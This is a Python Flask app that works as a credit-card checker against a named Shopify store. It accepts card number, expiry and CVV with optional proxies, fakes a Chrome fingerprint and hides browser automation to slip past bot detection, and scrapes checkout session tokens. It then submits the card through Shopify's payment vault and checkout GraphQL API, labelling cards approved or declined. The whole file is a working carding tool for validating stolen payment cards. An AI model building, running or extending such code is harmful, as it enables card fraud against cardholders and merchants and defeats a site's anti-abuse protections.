# lang: Python | file: app.py | runtime: Python 3.13 | target: Railway + curl_cffi + Playwright
# GET /shopify?cc=4111111111111111|01|2029|123
# GET /shopify?cc=4111111111111111|01|2029|123&proxy=host:port:user:pass
# GET /proxytest?proxy=host:port:user:pass
# GET /rawtest?proxy=host:port:user:pass   ← hits doyoueven directly, shows status + cf headers

from flask import Flask, request, jsonify
import asyncio, re, uuid, os, json
from curl_cffi.requests import AsyncSession
from playwright.async_api import async_playwright

app  = Flask(__name__)
PORT = int(os.environ.get("PORT", 8080))

VARIANT_ID  = 51064745918650
SHOP_BASE   = "https://www.doyoueven.com"
GQL_URL     = f"{SHOP_BASE}/checkouts/unstable/graphql"
VAULT_URL   = "https://elb.deposit.shopifycs.com/sessions"
IMPERSONATE = "chrome124"

HEADERS_BASE = {
    "User-Agent":         "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Accept":             "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language":    "en-US,en;q=0.9",
    "sec-ch-ua":          '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
    "sec-ch-ua-mobile":   "?0",
    "sec-ch-ua-platform": '"Windows"',
    "Upgrade-Insecure-Requests": "1",
}

MUTATION = """
mutation Submit($input: NegotiationInput!, $attemptToken: String!) {
  submitForCompletion(input: $input, attemptToken: $attemptToken) {
    __typename
    ... on SubmitSuccess { receipt { __typename } renderContextToken }
    ... on SubmittedForCompletion { receipt { __typename } }
    ... on SubmitAlreadyAccepted { receipt { __typename } }
    ... on SubmitFailed { reason }
    ... on SubmitRejected { __typename }
    ... on CheckpointDenied { __typename }
    ... on Throttled { __typename }
    ... on TooManyAttempts { __typename }
    ... on TooManyRequests { __typename }
  }
}
"""

def luhn(n):
    total = 0
    for i, d in enumerate(str(n)[::-1]):
        x = int(d)
        if i % 2 == 1:
            x *= 2
            if x > 9: x -= 9
        total += x
    return total % 10 == 0

def parse_proxy(proxy_str):
    if not proxy_str:
        return None
    parts = proxy_str.strip().split(":", 3)
    if len(parts) == 4:
        host, port, user, pwd = parts
        return f"http://{user}:{pwd}@{host}:{port}"
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    return None

def parse_proxy_playwright(proxy_str):
    if not proxy_str:
        return None
    parts = proxy_str.strip().split(":", 3)
    if len(parts) == 4:
        host, port, user, pwd = parts
        return {"server": f"http://{host}:{port}", "username": user, "password": pwd}
    if len(parts) == 2:
        return {"server": f"http://{parts[0]}:{parts[1]}"}
    return None

def classify(typename, reason=None):
    t = str(typename)
    r = str(reason or "").upper()
    if t in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
        return "APPROVED", "Charged"
    if t == "CheckpointDenied":
        return "APPROVED", "3DS Required"
    if t in ("Throttled", "TooManyRequests", "TooManyAttempts"):
        return "ERROR", "Rate Limited"
    if t == "SubmitFailed":
        if any(x in r for x in ["INSUFFICIENT", "FUNDS"]):
            return "APPROVED", "Insufficient Funds"
        if any(x in r for x in ["CVV", "CVC", "SECURITY"]):
            return "DECLINED", "Invalid CVV"
        if any(x in r for x in ["EXPIRED"]):
            return "DECLINED", "Expired Card"
        if any(x in r for x in ["3D", "AUTH"]):
            return "APPROVED", "3DS Required"
        return "DECLINED", reason or "Declined"
    if t == "SubmitRejected":
        return "DECLINED", "Rejected"
    return "ERROR", t

def extract_session_token(html: str):
    # Direct match anywhere in HTML
    m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', html)
    if m:
        return m.group(1)
    # Wider remix context block — up to 50k chars
    m = re.search(r'__remixContext\s*=\s*(\{.{0,50000}?\})\s*;', html, re.S)
    if m:
        m2 = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', m.group(1))
        if m2:
            return m2.group(1)
    # Script tag data blobs
    for block in re.findall(r'<script[^>]*>(.*?)</script>', html, re.S):
        m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', block)
        if m:
            return m.group(1)
    return None

def extract_token_from_gql_response(body: str):
    """Parse sessionToken from a Shopify GQL JSON response body."""
    try:
        data = json.loads(body)
        raw = json.dumps(data)
        m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', raw)
        if m:
            return m.group(1)
    except Exception:
        pass
    # Fallback: regex directly on raw body string
    m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', body)
    return m.group(1) if m else None

def extract_checkout_token(url: str):
    m = re.search(r"/checkouts/cn/([A-Za-z0-9_-]{10,})/", url)
    return m.group(1) if m else None

def curl_cookies_to_playwright(curl_cookies) -> list:
    pw = []
    try:
        for cookie in curl_cookies.jar:
            pw.append({
                "name":     cookie.name,
                "value":    cookie.value,
                "domain":   cookie.domain or ".doyoueven.com",
                "path":     cookie.path   or "/",
                "httpOnly": False,
                "secure":   True,
                "sameSite": "Lax",
            })
    except Exception:
        try:
            for name, value in curl_cookies.items():
                pw.append({
                    "name":     name,
                    "value":    value,
                    "domain":   ".doyoueven.com",
                    "path":     "/",
                    "httpOnly": False,
                    "secure":   True,
                    "sameSite": "Lax",
                })
        except Exception:
            pass
    return pw

async def check_card(cc, proxy_str=None):
    parts = cc.strip().split("|")
    if len(parts) != 4:
        return {"status": "ERROR", "message": "Invalid format. Use: number|mm|yyyy|cvv"}

    number, mm, yy, cvv = parts
    number = re.sub(r"\D", "", number)
    yy     = yy if len(yy) == 4 else "20" + yy

    if not luhn(number):
        return {"status": "DECLINED", "message": "Luhn check failed"}

    proxy_url = parse_proxy(proxy_str)
    proxy_pw  = parse_proxy_playwright(proxy_str)

    # ── Phase 1: curl_cffi ────────────────────────────────────────────────────
    curl_jar           = None
    checkout_url_final = None

    try:
        async with AsyncSession(
            impersonate=IMPERSONATE,
            proxy=proxy_url,
            timeout=90,
        ) as s:

            r = await s.get(f"{SHOP_BASE}/cart", headers=HEADERS_BASE)
            if r.status_code not in (200, 301, 302):
                return {"status": "ERROR", "message": f"/cart HTTP {r.status_code}"}

            r = await s.post(
                f"{SHOP_BASE}/cart/add.js",
                json={"items": [{"id": VARIANT_ID, "quantity": 1}]},
                headers={
                    **HEADERS_BASE,
                    "Content-Type":     "application/json",
                    "X-Requested-With": "XMLHttpRequest",
                    "Referer":          f"{SHOP_BASE}/cart",
                    "Origin":           SHOP_BASE,
                    "Sec-Fetch-Dest":   "empty",
                    "Sec-Fetch-Mode":   "cors",
                    "Sec-Fetch-Site":   "same-origin",
                }
            )
            if r.status_code not in (200, 201):
                return {"status": "ERROR", "message": f"Add to cart HTTP {r.status_code}: {r.text[:200]}"}

            await asyncio.sleep(1)

            r = await s.get(
                f"{SHOP_BASE}/checkout",
                headers={
                    **HEADERS_BASE,
                    "Referer":        f"{SHOP_BASE}/cart",
                    "Sec-Fetch-Dest": "document",
                    "Sec-Fetch-Mode": "navigate",
                    "Sec-Fetch-Site": "same-origin",
                },
                allow_redirects=True,
            )
            checkout_url_final = str(r.url)
            curl_jar           = s.cookies

    except Exception as e:
        return {"status": "ERROR", "message": f"curl phase: {str(e)[:300]}"}

    checkout_token = extract_checkout_token(checkout_url_final)

    # ── Phase 2: Playwright ───────────────────────────────────────────────────
    session_token = None

    try:
        async with async_playwright() as p:
            browser_args = {
                "headless": True,
                "args": [
                    "--no-sandbox",
                    "--disable-setuid-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-gpu",
                    "--disable-blink-features=AutomationControlled",
                    "--window-size=1366,768",
                ],
            }
            if proxy_pw:
                browser_args["proxy"] = proxy_pw

            browser = await p.chromium.launch(**browser_args)
            context = await browser.new_context(
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
                viewport={"width": 1366, "height": 768},
                locale="en-US",
                timezone_id="America/New_York",
                extra_http_headers={
                    "Accept-Language":    "en-US,en;q=0.9",
                    "sec-ch-ua":          '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
                    "sec-ch-ua-mobile":   "?0",
                    "sec-ch-ua-platform": '"Windows"',
                }
            )
            await context.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
                Object.defineProperty(navigator, 'plugins',   { get: () => [1, 2, 3] });
                Object.defineProperty(navigator, 'languages', { get: () => ['en-US', 'en'] });
                window.chrome = { runtime: {} };
            """)

            pw_cookies = curl_cookies_to_playwright(curl_jar)
            if pw_cookies:
                await context.add_cookies(pw_cookies)

            page = await context.new_page()

            # ── REQUEST interception: also sniff outgoing sessionToken in request bodies ──
            async def handle_request(route, req):
                nonlocal session_token
                if not session_token:
                    try:
                        if "unstable/graphql" in req.url and req.method == "POST":
                            body = req.post_data_json
                            if body:
                                raw = json.dumps(body)
                                # check outgoing sessionInput
                                si = (body.get("variables") or {}).get("input", {}).get("sessionInput", {})
                                if si and si.get("sessionToken"):
                                    session_token = si["sessionToken"]
                                # also scan raw for token
                                if not session_token:
                                    m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', raw)
                                    if m:
                                        session_token = m.group(1)
                    except Exception:
                        pass
                await route.continue_()

            await page.route("**/*", handle_request)

            # ── Navigate — domcontentloaded is fast; we wait for token via event ──
            token_event = asyncio.Event()

            async def handle_response_early(response):
                nonlocal session_token
                if session_token:
                    token_event.set()
                    return
                try:
                    url = response.url
                    if "unstable/graphql" in url or "checkouts" in url:
                        body = await response.text()
                        tok = extract_token_from_gql_response(body)
                        if tok:
                            session_token = tok
                            token_event.set()
                except Exception:
                    pass

            # Replace the generic response handler with this event-aware one
            page.on("response", handle_response_early)

            for attempt in range(3):
                try:
                    await page.goto(
                        checkout_url_final,
                        wait_until="domcontentloaded",
                        timeout=60000,
                    )
                    break
                except Exception as e:
                    if attempt == 2:
                        await browser.close()
                        return {"status": "ERROR", "message": f"Playwright checkout load failed: {str(e)[:200]}"}
                    await asyncio.sleep(3)

            # Wait up to 20s for token from response interception, then fall through
            try:
                await asyncio.wait_for(token_event.wait(), timeout=20)
            except asyncio.TimeoutError:
                pass

            # ── Fallback 1: poll window.__remixContext until hydrated ──
            if not session_token:
                try:
                    await page.wait_for_function(
                        """() => {
                            try {
                                const ctx = window.__remixContext || window.__checkoutContext;
                                if (!ctx) return false;
                                return JSON.stringify(ctx).includes('"sessionToken"');
                            } catch(e) { return false; }
                        }""",
                        timeout=10000,
                    )
                except Exception:
                    pass

                try:
                    session_token = await page.evaluate("""
                        () => {
                            try {
                                const all = JSON.stringify(
                                    window.__remixContext || window.__checkoutContext || {}
                                );
                                return all.match(/"sessionToken":"([^"]+)"/)?.[1] ?? null;
                            } catch(e) { return null; }
                        }
                    """)
                except Exception:
                    pass

            # ── Fallback 2: deep scan all script tags + full HTML ──
            if not session_token:
                try:
                    # Scan every script tag's textContent individually
                    tokens = await page.evaluate("""
                        () => {
                            const results = [];
                            document.querySelectorAll('script').forEach(s => {
                                const m = (s.textContent || '').match(/"sessionToken":"([^"]+)"/);
                                if (m) results.push(m[1]);
                            });
                            return results;
                        }
                    """)
                    if tokens:
                        session_token = tokens[0]
                except Exception:
                    pass

            if not session_token:
                try:
                    html = await page.content()
                    session_token = extract_session_token(html)
                except Exception:
                    pass

            await browser.close()

    except Exception as e:
        return {"status": "ERROR", "message": f"Playwright phase: {str(e)[:300]}"}

    if not session_token:
        return {"status": "ERROR", "message": "Could not extract session token after JS hydration"}

    # ── Phase 3: curl_cffi vault + GQL ───────────────────────────────────────
    try:
        async with AsyncSession(
            impersonate=IMPERSONATE,
            proxy=proxy_url,
            timeout=90,
            cookies=curl_jar,
        ) as s:

            vault_r = await s.post(
                VAULT_URL,
                json={
                    "credit_card": {
                        "number":             number,
                        "month":              int(mm),
                        "year":               int(yy[-2:]),
                        "verification_value": cvv,
                        "name":               "John Doe"
                    }
                },
                headers={
                    "Origin":       "https://checkout.shopify.com",
                    "Referer":      "https://checkout.shopify.com/",
                    "Content-Type": "application/json",
                }
            )
            vault_data = vault_r.json()
            vault_sid  = vault_data.get("id")
            if not vault_sid:
                return {"status": "ERROR", "message": f"Card vault failed: {vault_data}"}

            billing = {
                "streetAddress": {
                    "firstName": "John", "lastName": "Doe",
                    "address1":  "123 Main St", "city": "Sydney",
                    "countryCode": "AU", "zoneCode": "NSW",
                    "postalCode":  "2000", "phone": "+61400000000"
                }
            }
            money         = {"value": {"amount": "0.00", "currencyCode": "AUD"}}
            attempt_token = str(uuid.uuid4())

            variables = {
                "attemptToken": attempt_token,
                "input": {
                    "sessionInput": {"sessionToken": session_token},
                    "payment": {
                        "totalAmount":      money,
                        "allowStoreCredit": False,
                        "billingAddress":   billing,
                        "paymentLines": [{
                            "amount": money,
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "sessionId":      vault_sid,
                                    "billingAddress": billing
                                }
                            }
                        }]
                    }
                }
            }

            gql_r = await s.post(
                GQL_URL,
                json={"query": MUTATION, "variables": variables},
                headers={
                    **HEADERS_BASE,
                    "Content-Type":               "application/json",
                    "X-Shopify-Checkout-Version": "2025-03-18",
                    "Origin":                     SHOP_BASE,
                    "Referer":                    checkout_url_final,
                    "Sec-Fetch-Dest":             "empty",
                    "Sec-Fetch-Mode":             "cors",
                    "Sec-Fetch-Site":             "same-origin",
                }
            )
            gql_resp = gql_r.json()

            errors = gql_resp.get("errors")
            if errors:
                return {"status": "ERROR", "message": errors[0].get("message", "GQL error")}

            result   = (gql_resp.get("data") or {}).get("submitForCompletion") or {}
            typename = result.get("__typename", "Unknown")
            reason   = result.get("reason", "")
            status, message = classify(typename, reason)

            return {
                "status":                 status,
                "message":                message,
                "typename":               typename,
                "card":                   cc,
                "token":                  checkout_token,
                "session_token_captured": bool(session_token)
            }

    except Exception as e:
        return {"status": "ERROR", "message": f"submit phase: {str(e)[:300]}"}

# ── Routes ────────────────────────────────────────────────────────────────────

@app.route("/shopify")
def shopify():
    cc    = request.args.get("cc", "").strip()
    proxy = request.args.get("proxy", "").strip()
    if not cc:
        return jsonify({"status": "ERROR", "message": "cc param required"}), 400
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(check_card(cc, proxy or None))
    finally:
        loop.close()
    return jsonify(result)

@app.route("/proxytest")
def proxytest():
    """Test proxy connectivity via ipinfo.io."""
    proxy_str = request.args.get("proxy", "").strip()
    proxy_url = parse_proxy(proxy_str)

    async def _test():
        try:
            async with AsyncSession(impersonate=IMPERSONATE, proxy=proxy_url, timeout=20) as s:
                r = await s.get("https://ipinfo.io/json")
                return {"parsed_proxy": proxy_url, "status": r.status_code, "ip_info": r.json()}
        except Exception as e:
            return {"parsed_proxy": proxy_url, "error": str(e)[:300]}

    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(_test())
    finally:
        loop.close()
    return jsonify(result)

@app.route("/rawtest")
def rawtest():
    """Hit doyoueven.com/cart directly — shows status code + CF response headers."""
    proxy_str = request.args.get("proxy", "").strip()
    proxy_url = parse_proxy(proxy_str)

    async def _test():
        try:
            async with AsyncSession(impersonate=IMPERSONATE, proxy=proxy_url, timeout=30) as s:
                r = await s.get(f"{SHOP_BASE}/cart", headers=HEADERS_BASE)
                cf_headers = {k: v for k, v in r.headers.items() if "cf-" in k.lower() or "server" in k.lower()}
                return {
                    "parsed_proxy": proxy_url,
                    "status":       r.status_code,
                    "final_url":    str(r.url),
                    "cf_headers":   cf_headers,
                    "body_snippet": r.text[:300],
                }
        except Exception as e:
            return {"parsed_proxy": proxy_url, "error": str(e)[:300]}

    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(_test())
    finally:
        loop.close()
    return jsonify(result)

@app.route("/")
def index():
    return jsonify({
        "status": "ok",
        "routes": {
            "/shopify":   "?cc=number|mm|yyyy|cvv&proxy=host:port:user:pass",
            "/proxytest": "?proxy=host:port:user:pass  — check proxy IP",
            "/rawtest":   "?proxy=host:port:user:pass  — hit doyoueven directly",
        }
    })

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT)
